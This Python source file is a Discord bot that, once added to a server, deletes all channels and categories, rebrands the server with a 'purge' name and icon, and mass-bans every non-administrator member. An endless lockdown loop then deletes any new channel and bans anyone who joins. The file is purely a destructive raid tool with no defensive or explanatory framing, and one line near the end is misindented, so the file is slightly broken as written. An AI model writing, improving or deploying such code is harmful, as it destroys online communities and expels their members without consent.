import asyncio
import discord

from settings import TOKEN, ban_member, get_server_name, get_speed_preset, load_guild_icon

SERVER_NAME = get_server_name()
speeds = get_speed_preset()

intents = discord.Intents.all()
bot = discord.Client(intents=intents)

failed_guilds = set()


async def server_rebrand(guild):
    print(f"[REBRAND] Starting rebrand with name={SERVER_NAME!r}")
    try:
        icon = load_guild_icon("purge.png")
        kwargs = {"name": SERVER_NAME, "description": ""}
        if icon:
            kwargs["icon"] = icon
        await guild.edit(**kwargs)
        print(f"[REBRAND OK] Renamed and rebranded")
    except Exception as e:
        print(f"[REBRAND FAIL] {e}")


async def instant_wipe(guild):
    deletables = list(guild.channels) + list(guild.voice_channels)
    for cat in guild.categories:
        deletables.extend(cat.channels)
    deletables = list({obj for obj in deletables if obj and hasattr(obj, "delete")})
    if not deletables:
        print(f"[WIPE] No channels to delete")
        return
    print(f"[WIPE] Attempting to delete {len(deletables)} channels/categories")
    results = await asyncio.gather(*(obj.delete(reason="purge") for obj in deletables), return_exceptions=True)
    for obj, res in zip(deletables, results):
        obj_id = obj.id
        obj_name = getattr(obj, 'name', obj_id)
        if isinstance(res, Exception):
            print(f"[WIPE FAIL] Failed to delete {obj_name} ({obj_id}): {res}")
        else:
            print(f"[WIPE SUCCESS] Deleted {obj_name} ({obj_id})")
    ok = sum(1 for r in results if not isinstance(r, Exception))
    print(f"[WIPE SUMMARY] {ok}/{len(deletables)} deletions successful")


async def rapid_ban_wave(guild):
    members = [m for m in guild.members if m != bot.user and not m.guild_permissions.administrator]
    if not members:
        print(f"[BAN] No members to ban")
        return
    print(f"[BAN] Attempting to ban {len(members)} targets")
    results = await asyncio.gather(*(ban_member(m, "purge") for m in members), return_exceptions=True)
    for member, res in zip(members, results):
        if isinstance(res, Exception):
            print(f"[BAN FAIL] Failed to ban ({member.id}): {res}")
        else:
            print(f"[BAN SUCCESS] Banned ({member.id})")
    ok = sum(1 for r in results if not isinstance(r, Exception))
    print(f"[BAN SUMMARY] {ok}/{len(members)} bans successful")


async def lockdown_loop():
    while True:
        try:
            for guild in list(bot.guilds):
                if guild.id in failed_guilds or not guild.me.guild_permissions.ban_members:
                    continue
                deletables = [c for c in guild.channels if hasattr(c, "delete")]
                if deletables:
                    await asyncio.gather(*(c.delete(reason="lockdown") for c in deletables), return_exceptions=True)
            await asyncio.sleep(0.2)
        except Exception:
            await asyncio.sleep(0.2)


@bot.event
async def on_guild_channel_create(channel):
    try:
        await asyncio.sleep(0.1)
        await channel.delete(reason="lockdown")
    except Exception:
        pass


@bot.event
async def on_member_join(member):
    if member == bot.user or member.guild_permissions.administrator:
        return
    try:
        await asyncio.sleep(0.1)
        await ban_member(member, "join")
    except Exception:
        pass


@bot.event
async def on_ready():
    print(f"[PURGE] {bot.user} | server_name={SERVER_NAME!r} | speed preset active")
    for guild in bot.guilds:
        try:
            await instant_wipe(guild)
            await asyncio.sleep(speeds["delete_delay"])
            await server_rebrand(guild)
            await asyncio.sleep(speeds["rebrand_delay"])
            await rapid_ban_wave(guild)
            await asyncio.sleep(speeds["ban_delay"])
        except Exception as e:
            print(f"[ERROR] {e}")
     asyncio.create_task(lockdown_loop())


if __name__ == "__main__":
    bot.run(TOKEN)
